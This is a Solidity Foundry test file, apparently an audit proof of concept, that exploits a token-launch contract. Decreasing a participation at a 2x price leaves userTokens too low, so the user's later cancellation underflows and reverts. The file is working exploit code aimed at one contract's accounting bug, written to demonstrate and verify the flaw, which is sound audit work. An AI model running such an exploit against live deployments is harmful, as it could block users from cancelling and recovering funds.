// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_312_L04_r2 is ExhibitHarness {
    bytes32 constant GROUP = keccak256("exhibit.group.2x");
    bytes32 constant U1 = keccak256("exhibit.user1");
    bytes32 constant U2 = keccak256("exhibit.user2");
    bytes32 constant P1 = keccak256("exhibit.p1");
    bytes32 constant P2 = keccak256("exhibit.p2");
    bytes32 constant P1_NEW = keccak256("exhibit.p1.new");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _victim(user1);

        _setupGroup();
        _participate(user1, U1, P1, 1000 * 10 ** launch.tokenDecimals());
        _participate(user2, U2, P2, 500 * 10 ** launch.tokenDecimals());

        // Before probe: a fresh legitimate cancellation succeeds.
        CancelParticipationRequest memory c2 = _cancelReq(P2, U2, user2);
        bytes memory sig2 = _signRequest(abi.encode(c2));
        vm.prank(user2);
        bool okBefore = _probe(
            "cancelParticipation",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (c2, sig2))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: update user1's participation down from 1000 to 800 tokens.
        // At 2x price, refund currency is 400, so userTokens becomes 600 instead of 800.
        UpdateParticipationRequest memory u = _updateReq(P1, P1_NEW, U1, user1, 800 * 10 ** launch.tokenDecimals());
        bytes memory sigU = _signRequest(abi.encode(u));
        vm.prank(user1);
        launch.updateParticipation(u, sigU);

        // After probe: user1's cancellation now underflows because userTokens(600) < tokenAmount(800).
        CancelParticipationRequest memory c1 = _cancelReq(P1_NEW, U1, user1);
        bytes memory sig1 = _signRequest(abi.encode(c1));
        vm.prank(user1);
        bool okAfter = _probe(
            "cancelParticipation",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (c1, sig1))
        );
        assertFalse(okAfter, "after probe succeeded");
    }

    function _setupGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({
            tokenPriceBps: 2 * 10 ** currency.decimals(),
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cfg, settings);
    }

    function _participate(address user, bytes32 userId, bytes32 pid, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 cost = _getCurrencyAmount(GROUP, address(currency), tokenAmount);
        vm.startPrank(user);
        currency.approve(address(launch), cost);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateReq(
        bytes32 prevId,
        bytes32 newId,
        bytes32 userId,
        address user,
        uint256 tokenAmount
    ) private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _cancelReq(
        bytes32 pid,
        bytes32 userId,
        address user
    ) private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
